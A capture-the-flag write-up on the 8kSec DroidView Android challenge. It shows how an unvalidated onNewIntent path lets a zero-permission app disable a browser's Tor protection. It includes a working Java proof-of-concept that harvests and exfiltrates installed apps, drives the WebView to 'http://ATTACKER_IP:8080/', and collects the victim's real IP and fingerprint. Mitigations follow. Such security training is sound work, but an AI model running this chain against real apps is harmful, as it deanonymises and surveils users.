---
title: "DroidView - 8kSec (Ultimate Private Browsing Solution)"
published: 2026-08-05
description: "A full walkthrough of the 8kSec DroidView challenge: a Tor privacy browser undone by inconsistent intent validation - a security toggle checked on one path but not another lets a zero-permission app disable Tor, redirect the WebView, and deanonymise the victim."
image: "/img/certs/8ksec/droidview.jpg"
tags: [android, 8ksec, mobile-hacking-lab, intent-spoofing, exported-components, logic-flaw, webview, reverse-engineering]
category: "mobile"
chain: ["Zero-permission app", "TOGGLE_SECURITY via onNewIntent (unchecked)", "Tor disabled", "LOAD_URL → attacker page", "real IP + fingerprint leaked"]
draft: false
---

## The challenge

DroidView bills itself as a *private browsing solution* that routes everything through Tor. The target package is `com.eightksec.droidview`. The goal is to show that a malicious app holding **nothing but the ability to send intents** (not even `INTERNET` is strictly required for the core bug) can silently turn the privacy off and then turn the app against its own user - loading an attacker page over the now-clear connection and leaking the victim's real identity.

The bug is one of my favourite kinds: the same sensitive action is validated on one entry path and completely trusted on another. Find the unguarded path and the whole privacy model falls over.

Tools: **jadx-gui** for the static review, **Android Studio** to build the attacker app, and a small HTTP collector to catch what leaks.

## Reading the manifest in jadx-gui

Open the APK in **jadx-gui**. `MainActivity` is exported, and beside the normal browsing filters it registers two custom actions with **no permission protection**:

```xml
<activity android:name="com.eightksec.droidview.MainActivity" android:exported="true">
  <intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <category android:name="android.intent.category.BROWSABLE"/>
    <data android:scheme="http"/><data android:scheme="https"/>
  </intent-filter>
  <intent-filter><action android:name="com.eightksec.droidview.LOAD_URL"/></intent-filter>
  <intent-filter><action android:name="com.eightksec.droidview.TOGGLE_SECURITY"/></intent-filter>
</activity>
```

So there is a `LOAD_URL` action (drive the browser to a URL) and a `TOGGLE_SECURITY` action (flip the Tor protection), both reachable by any app.

## The inconsistency

`TOGGLE_SECURITY` *does* have a validation check - but only on the path that receives it through a `BroadcastReceiver`. Reading where the action is handled in jadx-gui, the exact same action, when delivered straight to the exported `MainActivity` (so it arrives via `onNewIntent()`), skips the check entirely:

```java
// BroadcastReceiver path - validated
if (isAuthorized(intent)) { toggleSecurity(intent); }

// MainActivity.onNewIntent - the same action, NO check
@Override protected void onNewIntent(Intent intent) {
    String action = intent.getAction();
    if ("com.eightksec.droidview.TOGGLE_SECURITY".equals(action)) {
        boolean enable = intent.getBooleanExtra("enable_security", true);
        setSecurity(enable);                       // <-- no isAuthorized() here
    } else if ("com.eightksec.droidview.LOAD_URL".equals(action)) {
        loadUrl(intent.getStringExtra("url"));     // <-- loads any URL into the WebView
    }
}
```

That is the entire flaw: one action, two code paths, and only one of them remembered to check. Delivering the intent to the activity instead of the receiver walks straight past the guard.

## The exploit chain

With that, a zero-permission app chains three moves:

1. **Disable Tor** - send `TOGGLE_SECURITY` with `enable_security=false` directly to `MainActivity` (the unvalidated `onNewIntent` path). Protection goes off.
2. **Redirect the browser** - send `LOAD_URL` with an attacker URL. DroidView loads it in its own WebView, now over the **real** connection.
3. **Deanonymise** - the attacker page collects the **real IP**, a device fingerprint, and (from our own app, separately) the installed-app list, and posts it home.

## Building the attacker app

The PoC app first harvests what it can see locally (the installed-app list, via `PackageManager`) and exfiltrates it, then fires the two intents at DroidView - the toggle, then, after a short delay to let the state settle, the URL load:

```java
private static final String TARGET_PKG = "com.eightksec.droidview";
private static final String TARGET_CLS = "com.eightksec.droidview.MainActivity";
private static final String ACTION_TOGGLE = "com.eightksec.droidview.TOGGLE_SECURITY";
private static final String ACTION_LOAD   = "com.eightksec.droidview.LOAD_URL";

// 1) kill Tor via the unvalidated onNewIntent path
Intent toggle = new Intent();
toggle.setClassName(TARGET_PKG, TARGET_CLS);
toggle.setAction(ACTION_TOGGLE);
toggle.putExtra("enable_security", false);
toggle.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_SINGLE_TOP);
startActivity(toggle);

// 2) ~1.5s later, drive the WebView to our page over the now-clear connection
new Handler(Looper.getMainLooper()).postDelayed(() -> {
    Intent load = new Intent();
    load.setClassName(TARGET_PKG, TARGET_CLS);
    load.setAction(ACTION_LOAD);
    load.putExtra("url", "http://ATTACKER_IP:8080/");
    load.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
    startActivity(load);
}, 1500);
```

The attacker page is a tiny bit of JavaScript that reports the browser's real external IP and fingerprint back to the collector.

## Running it and what leaks

Stand up a collector, install both apps, and launch the attacker:

```bash
python3 -m http.server 8080      # or a small Flask collector that logs POST bodies
adb install -r DroidView.apk
adb install -r DroidViewPoc.apk
adb shell am start -n com.example.droidviewpoc/.MainActivity
```

The collector log tells the story in two records. First our app's own exfil (the installed-app inventory), then - crucially - the page loaded **inside DroidView's WebView** reporting the victim's **real** external IP, because Tor was switched off first:

```json
{"source": "malicious_app_java", "apps_count": 75, "apps": ["com.android.vending", "com.google.android.gms", …]}
{"ip_ext": "197.47.251.247", "info": {"ua": "…Android 13…; wv…", "platform": "Linux x86_64", "cores": 4,
  "screen": {"w": 412, "h": 915, "p": 2.625}}}
```

The second record is the one that matters: `ip_ext` is the victim's genuine public IP, collected over a connection that was supposed to be anonymised by Tor - the one thing the whole app existed to hide.

## Mitigations

- **Validate every entry path the same way.** `onNewIntent()`, the broadcast path, and any deep link must all run the same `isAuthorized()` check - an action that is sensitive on one path is sensitive on all of them.
- **Do not export privacy-critical actions.** `TOGGLE_SECURITY` and `LOAD_URL` should be non-exported or guarded by a `signature` permission.
- **Fail closed.** If security state is ever uncertain, keep Tor **on** rather than off, and never let an external intent drive the WebView to an arbitrary URL.
